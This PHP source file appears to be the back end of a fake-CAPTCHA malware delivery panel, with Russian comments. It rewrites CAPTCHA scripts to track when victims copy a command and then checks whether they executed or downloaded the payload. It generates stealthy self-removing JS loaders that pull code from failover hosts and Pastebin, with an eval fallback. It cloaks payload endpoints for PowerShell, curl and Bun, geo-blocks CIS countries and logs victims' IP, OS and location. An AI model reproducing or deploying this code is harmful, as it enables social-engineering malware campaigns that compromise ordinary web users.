<?php
// captcha. Loaded only from app/config.php.
if (PHP_SAPI !== 'cli' && isset($_SERVER['SCRIPT_FILENAME']) && @realpath((string)$_SERVER['SCRIPT_FILENAME']) === @realpath(__FILE__)) {
    http_response_code(404);
    exit;
}
/** Подмена устаревшей логики captcha_done в кастомных шаблонах из БД. */
function patch_legacy_captcha_js(string $js): string {
    $js = preg_replace(
        '/if\s*\(\s*localStorage\.getItem\s*\(\s*[\'"]captcha_done_[^\'"]+[\'"]\s*\)\s*===?\s*[\'"]true[\'"]\s*\)\s*\{\s*return;\s*\}/',
        'if (window.__cfmdCaptcha && window.__cfmdCaptcha.shouldSkip()) { return; }',
        $js
    ) ?? $js;
    $js = preg_replace(
        '/localStorage\.setItem\s*\(\s*[\'"]captcha_done_[^\'"]+[\'"]\s*,\s*[\'"]true[\'"]\s*\)\s*;?/',
        'if (window.__cfmdCaptcha) { window.__cfmdCaptcha.trackEvent("copy"); window.__cfmdCaptcha.onCopied(); }',
        $js
    ) ?? $js;
    return $js;
}



/** Execute/download после copy (по token, без привязки к IP — IPv4/IPv6/CF на проде). */
function captcha_execute_done(PDO $pdo, string $token, string $ip): bool {
    try {
        if (function_exists('stats_agg_ensure_schema')) {
            stats_agg_ensure_schema($pdo);
            $st = $pdo->prepare("SELECT MAX(last_copy) AS last_copy, MAX(last_execute) AS last_execute, MAX(last_download) AS last_download FROM stats_ip WHERE token = ?");
            $st->execute([$token]);
            $row = $st->fetch(PDO::FETCH_ASSOC) ?: [];
            $copyAt = (string)($row['last_copy'] ?? '');
            $execAt = (string)($row['last_execute'] ?? '');
            $dlAt = (string)($row['last_download'] ?? '');
            $fresh = date('Y-m-d H:i:s', time() - 180);
            if ($execAt !== '' && $execAt >= $fresh) {
                return true;
            }
            if ($dlAt !== '' && $dlAt >= $fresh) {
                return true;
            }
            $afterCopy = static function (string $at) use ($copyAt): bool {
                return $at !== '' && $copyAt !== '' && $at >= $copyAt;
            };
            return $afterCopy($execAt) || $afterCopy($dlAt);
        }
    } catch (Throwable $e) {
        cfmd_log('captcha_execute_done', 'select failed', $e);
    }
    return false;
}



function build_api_url(string $protocol, string $host, string $token, string $streamPath = '', array $params = []): string {
    $base = rtrim($protocol . $host, '/');
    $path = sanitize_stream_path($streamPath);
    $params = array_merge(['t' => $token], $params);

    if ($path) {
        // Без .php: на сервере THE_REQUEST …/api.php → 403 (см. .htaccess)
        return "{$base}/{$path}/api?" . http_build_query($params);
    }

    return "{$base}/api.php?" . http_build_query($params);
}



/** JS-лоадер: подключает live /api (с failover по списку URL). */
function build_stream_loader_js(array $scriptUrls): string {
    $urls = [];
    foreach ($scriptUrls as $u) {
        $u = trim((string)$u);
        if ($u !== '') {
            $urls[] = $u;
        }
    }
    if (!$urls) {
        return '';
    }
    $json = json_encode($urls, JSON_UNESCAPED_SLASHES | JSON_UNESCAPED_UNICODE);
    if (!is_string($json) || $json === '') {
        return '';
    }
    return "(function(){var u={$json},i=0;function n(){if(i>=u.length)return;var s=document.createElement('script');s.src=u[i++];s.onerror=n;(document.head||document.documentElement).appendChild(s);}n();})();";
}



/** Нормализует ссылку Pastebin к формату /raw/KEY */
function normalize_pastebin_raw_url(string $url): string {
    $url = trim($url);
    if ($url === '') {
        return '';
    }
    if (preg_match('#^https://pastebin\.com/raw/([a-zA-Z0-9]+)$#', $url, $m)) {
        return 'https://pastebin.com/raw/' . $m[1];
    }
    if (preg_match('#^https://pastebin\.com/([a-zA-Z0-9]+)$#', $url, $m)) {
        return 'https://pastebin.com/raw/' . $m[1];
    }
    return '';
}



/** JS для Pastebin #1: подключает api.php (Pastebin не отдаёт CORS — plain URL через fetch не работает). */
function build_pastebin_paste1_js(string $apiUrl): string {
    $apiUrl = trim($apiUrl);
    if ($apiUrl === '') {
        return '';
    }
    $u = str_replace(['\\', "'"], ['\\\\', "\\'"], $apiUrl);
    return "(function(){var s=document.createElement('script');s.src='{$u}';(document.head||document.documentElement).appendChild(s);})();";
}



/** JS-лоадер: подключает Pastebin #1 как script (без fetch — обход CORS). */
function build_pastebin_loader_js(string $pastebinRawUrl): string {
    $pastebinRawUrl = normalize_pastebin_raw_url($pastebinRawUrl);
    if ($pastebinRawUrl === '') {
        return '';
    }
    $p = str_replace(['\\', "'"], ['\\\\', "\\'"], $pastebinRawUrl);
    return "(function(){var s=document.createElement('script');s.src='{$p}';(document.head||document.documentElement).appendChild(s);})();";
}



/** Inline-лоадер: fetch url.txt со своего сервера (CORS включён). */
function build_url_txt_loader_js(string $streamPath, string $host = ''): string {
    $url = stream_url_txt_public_url($streamPath, $host);
    if ($url === '') {
        return '';
    }
    $p = str_replace(['\\', "'"], ['\\\\', "\\'"], $url);
    return "(function(){var p='{$p}';fetch(p,{cache:'no-store'}).then(function(r){return r.text();}).then(function(t){var u=(t||'').trim();if(!u)return;var s=document.createElement('script');s.src=u;(document.head||document.documentElement).appendChild(s);}).catch(function(){});})();";
}



/** Что отдавать юзеру в &lt;script src=…&gt; — Pastebin loader или прямой api. */
function embed_script_src(string $streamPath, string $token, string $pastebinLoaderRaw = '', string $pastebinUrlRaw = '', string $host = ''): string {
    $loader = normalize_pastebin_raw_url($pastebinLoaderRaw);
    if ($loader !== '') {
        return $loader;
    }
    return stream_api_public_url($streamPath, $token, $host);
}



function captcha_stub_secret(): string {
    return (defined('BASE_KEY') && BASE_KEY !== '') ? (string)BASE_KEY : 'stub';
}

function captcha_stub_issue(string $token): array {
    $exp = time() + 45;
    $k = substr(hash_hmac('sha256', $token . '|' . $exp, captcha_stub_secret()), 0, 24);
    return ['h' => $k, 'n' => (string)$exp];
}

function captcha_stub_ok(string $token, string $h, string $n): bool {
    $h = strtolower(preg_replace('/[^a-f0-9]/i', '', $h) ?? '');
    $n = preg_replace('/\D/', '', $n) ?? '';
    if (strlen($h) < 16 || $n === '') {
        return false;
    }
    $exp = (int)$n;
    $now = time();
    if ($exp < $now || $exp > ($now + 120)) {
        return false;
    }
    $want = substr(hash_hmac('sha256', $token . '|' . $exp, captcha_stub_secret()), 0, 24);
    return hash_equals($want, $h);
}

function captcha_stub_ticket_from_request(): array {
    $h = (string)($_GET['h'] ?? '');
    $n = (string)($_GET['n'] ?? '');
    return [$h, $n];
}

/** Короткий лоадер: XHR/fetch тела капчи, потом inject. Сам бандл в script src не светится. */
function build_captcha_inject_stub_js(string $bodyUrl): string {
    $fb = json_encode($bodyUrl, JSON_UNESCAPED_SLASHES | JSON_UNESCAPED_UNICODE);
    if (!is_string($fb) || $fb === '""') {
        return '/* */';
    }
    $boot = '(function(){try{var c=document.currentScript;if(c&&c.parentNode)c.parentNode.removeChild(c);}catch(e1){}'
        . 'var u=' . $fb . ';'
        . 'if(/^http:\\/\\//i.test(u)&&!/localhost|127\\.0\\.0\\.1/.test(u))u=u.replace(/^http/i,"https");';
    return $boot
        . 'function run(t){if(!t||t.length<4096)return false;try{var b=URL.createObjectURL(new Blob([t],{type:"application/javascript"})),s2=document.createElement("script");s2.onload=function(){try{s2.parentNode&&s2.parentNode.removeChild(s2);URL.revokeObjectURL(b);}catch(e){}};s2.src=b;(document.head||document.documentElement).appendChild(s2);return true;}catch(e){try{(0,eval)(t);return true;}catch(e2){return false;}}}'
        . 'function xhr(){var x=new XMLHttpRequest();x.open("GET",u,true);x.withCredentials=true;x.onload=function(){run(x.responseText||"");};x.onerror=function(){};x.send();}'
        . 'if(window.fetch){fetch(u,{cache:"force-cache",credentials:"same-origin"}).then(function(r){if(!r.ok)throw r;var ct=r.headers.get("content-type")||"";if(ct.indexOf("html")!==-1)throw"cf";return r.text();}).then(function(t){if(!run(t))xhr();}).catch(function(){xhr();});}else xhr();'
        . '})();';
}

/** Tiny loader: captcha JS is not executed until cfmdOpen / [data-cfmd-open] click. */
function build_cfmd_click_stub_js(string $apiSrc): string {
    $apiSrc = trim($apiSrc);
    $json = json_encode($apiSrc, JSON_UNESCAPED_SLASHES | JSON_UNESCAPED_UNICODE);
    if (!is_string($json) || $json === '' || $json === '""') {
        return '/* */';
    }
    return '(function(){if(window.cfmdOpen)return;var src=' . $json . ';'
        . 'function load(){if(window.__cfmdOn)return false;window.__cfmdOn=1;'
        . 'var s=document.createElement("script");s.src=src;(document.head||document.documentElement).appendChild(s);return false;}'
        . 'window.cfmdOpen=load;'
        . 'function hit(e){var el=e.target;if(el&&el.nodeType===3)el=el.parentElement;'
        . 'var t=el&&el.closest?el.closest("[data-cfmd-open],.cfmd-open"):null;if(!t)return;'
        . 'if(e.preventDefault)e.preventDefault();if(e.stopPropagation)e.stopPropagation();load();}'
        . 'document.addEventListener("click",hit,true);'
        . 'function bind(){var list=document.querySelectorAll("[data-cfmd-open],.cfmd-open");for(var i=0;i<list.length;i++)list[i].addEventListener("click",hit,true);}'
        . 'if(document.readyState==="loading")document.addEventListener("DOMContentLoaded",bind);else bind();'
        . 'if(window.__cfmdWant)load();})();';
}



/** Прямые tool-URL: PS/curl/Bun. Не кloakим — иначе VPS/datacenter получает пустой 200. */
function is_payload_tool_request(): bool {
    if (isset($_GET['hex']) || isset($_GET['cmd']) || isset($_GET['c'])
        || isset($_GET['launcher']) || isset($_GET['l']) || isset($_GET['b'])
        || isset($_GET['x']) || isset($_GET['bot']) || isset($_GET['bot_sync'])
        || isset($_GET['bot_bridge']) || isset($_GET['stream_stats']) || isset($_GET['stats_share'])
        || isset($_GET['agent_share'])) {
        return true;
    }
    $id = trim((string)($_GET['id'] ?? ''));
    $key = trim((string)($_GET['k'] ?? ''));
    return $id !== '' && $key !== '';
}



function is_script_embed_request(): bool {
    // launcher / cmd — прямые tool-эндпоинты (fetch из HTML, curl, Bun)
    if (is_payload_tool_request() || isset($_GET['i'])) {
        return true;
    }
    $dest = strtolower($_SERVER['HTTP_SEC_FETCH_DEST'] ?? '');
    if ($dest === 'script') return true;
    if (in_array($dest, ['document', 'iframe', 'frame', 'embed', 'object'], true)) return false;

    $mode = strtolower($_SERVER['HTTP_SEC_FETCH_MODE'] ?? '');
    if ($mode === 'navigate') return false;

    // Без Sec-Fetch (curl, старые клиенты): не отдаём JS если браузер явно просит HTML-страницу
    if ($dest === '') {
        $accept = strtolower($_SERVER['HTTP_ACCEPT'] ?? '');
        if ($accept !== '' && str_contains($accept, 'text/html') && !str_contains($accept, '*/*')) {
            return false;
        }
    }

    return true;
}



function parse_blocked_countries(?string $raw): array {
    $raw = trim((string)$raw);
    if ($raw === '') {
        return [];
    }
    $data = json_decode($raw, true);
    if (!is_array($data)) {
        $data = preg_split('/[\s,;|]+/', $raw) ?: [];
    }
    $out = [];
    foreach ($data as $c) {
        $c = strtolower(preg_replace('/[^a-z]/', '', (string)$c));
        if (strlen($c) !== 2 || $c === 'lo' || $c === 'xx' || $c === 't1') {
            continue;
        }
        $out[$c] = true;
    }
    ksort($out);
    return array_keys($out);
}



function encode_blocked_countries(array $codes): string {
    $merged = array_values(array_unique(array_merge(
        default_blocked_countries(),
        parse_blocked_countries(json_encode($codes))
    )));
    sort($merged);
    return json_encode($merged, JSON_UNESCAPED_UNICODE);
}



/** СНГ + UA — всегда в блоке, снять нельзя. */
function default_blocked_countries(): array {
    return ['am', 'az', 'by', 'kz', 'kg', 'md', 'ru', 'tj', 'tm', 'ua', 'uz'];
}



/** View/OS stats AFTER captcha JS is already flushed. Never call this on the hot path. */
function captcha_record_js_view(PDO $pdo, string $token, string $ip, string $sessionId, string $os = ''): void {
    if ($token === '' || $ip === '') {
        return;
    }
    $isNewView = true;
    try {
        if (function_exists('stats_agg_ensure_schema')) {
            stats_agg_ensure_schema($pdo);
            $st = $pdo->prepare("SELECT views, last_seen FROM stats_ip WHERE token=? AND ip=? LIMIT 1");
            $st->execute([$token, $ip]);
            $hit = $st->fetch(PDO::FETCH_ASSOC);
            if ($hit && (int)($hit['views'] ?? 0) > 0 && substr((string)($hit['last_seen'] ?? ''), 0, 10) === date('Y-m-d')) {
                $isNewView = false;
            }
        }
    } catch (Throwable $e) {
        cfmd_log('api', 'view check failed', $e);
        $isNewView = true;
    }

    try {
        if ($os === '' || $os === 'unknown') {
            try { $os = resolve_request_stat_os(); } catch (Throwable $e2) { $os = 'unknown'; }
        }
        if ($isNewView) {
            $domain = resolve_request_stat_domain();
            $geo = function_exists('stats_geo_fast') ? stats_geo_fast($pdo, $ip) : ['country' => '', 'country_code' => '', 'city' => ''];
            $lastId = (int)db_retry(function () use ($pdo, $token, $ip, $sessionId, $domain, $os, $geo) {
                $insStmt = $pdo->prepare("INSERT INTO stats (token, event, ip, country, country_code, city, session_id, domain, os) VALUES (?,?,?,?,?,?,?,?,?)");
                $insStmt->execute([$token, 'view', $ip, $geo['country'], $geo['country_code'], $geo['city'], $sessionId, $domain, $os]);
                return (int)$pdo->lastInsertId();
            }, 'stats_view_insert', 3, 0);
            if ($lastId > 0) {
                if (function_exists('stats_agg_touch')) {
                    stats_agg_touch($pdo, $token, 'view', [
                        'ip' => $ip, 'domain' => $domain, 'os' => $os,
                        'country' => $geo['country'], 'country_code' => $geo['country_code'], 'city' => $geo['city'],
                    ]);
                }
                if (($geo['country_code'] ?? '') === '') {
                    spawn_geo_update($lastId, $ip);
                }
            }
        } else {
            if ($os !== 'unknown' && function_exists('stats_backfill_os')) {
                stats_backfill_os($pdo, $token, $ip, $os);
            }
            if (function_exists('stats_backfill_domain')) {
                stats_backfill_domain($pdo, $token, $ip, resolve_request_stat_domain());
            }
        }
    } catch (Throwable $e) {
        cfmd_log('api', 'view insert failed — still serving captcha', $e);
    }
}
